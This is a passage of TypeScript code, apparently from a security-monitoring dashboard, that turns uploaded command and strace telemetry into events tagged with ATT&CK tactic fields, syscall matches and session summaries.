        mode: meta?.mode ?? "interactive",
        cwd: cwdByKey.get(`${session_id}|${command_ts}`) ?? "/home/deploy",
        cmd,
        raw,
        encoding: raw ? (/^[0-9a-fA-F\s]+$/.test(raw) ? "hex" : "base64") : undefined,
        previous_tactic: null,
        predicted_tactic_id: "TA0007",
        predicted_tactic_name: "Unclassified (cleaner-only)",
        confidence: 0,
        severity: inferSeverity("TA0007", 0.5, cmd, Boolean(raw)),
        likely_next_tactics: [],
        possible_techniques: [],
        session_progression: [],
        all_tactic_probabilities: {},
        syscalls: [],
        raw_jsonl: JSON.stringify(row, null, 2),
      });
    });
  }

  if (events.length > 0 && parsedSyscalls.length > 0) {
    // Attach strace lines deterministically by matching command executable token when possible.
    for (const ev of events) {
      const bin = ev.cmd.trim().split(/\s+/)[0]?.replace(/^.*\//, "") ?? "";
      if (!bin) continue;
      const matched = parsedSyscalls.filter(s => s.args.includes(bin)).slice(0, 12);
      if (matched.length > 0) ev.syscalls = matched;
    }
    if (events.every(ev => ev.syscalls.length === 0)) {
      events[0]!.syscalls = parsedSyscalls.slice(0, 20);
    }
  }

  events.sort((a, b) => b.command_ts.localeCompare(a.command_ts));

  const activeIds = new Set<string>();
  for (const [id, meta] of sessionMeta.entries()) {
    if (meta.active) activeIds.add(id);
  }

  const notes: string[] = [];
  if (intentRows.length === 0 && cleanRows.length > 0) {
    notes.push("Loaded cleaner output without intent_output_log.jsonl — tactic classification shows cleaner-only state.");
  }
  if (parsedSyscalls.length > 0) {
    notes.push(`Parsed ${parsedSyscalls.length} strace syscall entries from clean_syscalls.log.`);
  }

  return {
    source: bundle.source ?? "uploaded",
    sourceLabel: bundle.sourceLabel ?? "Loaded JSONL telemetry",
    loadedAt: new Date().toISOString(),
    hostLabel: "web-prod-01",
    events,
    sessions: buildSessions(events, sessionMeta.size > 0 ? activeIds : new Set()),
    rawSyscallsCount: parsedSyscalls.length,
    notes,
  };
}
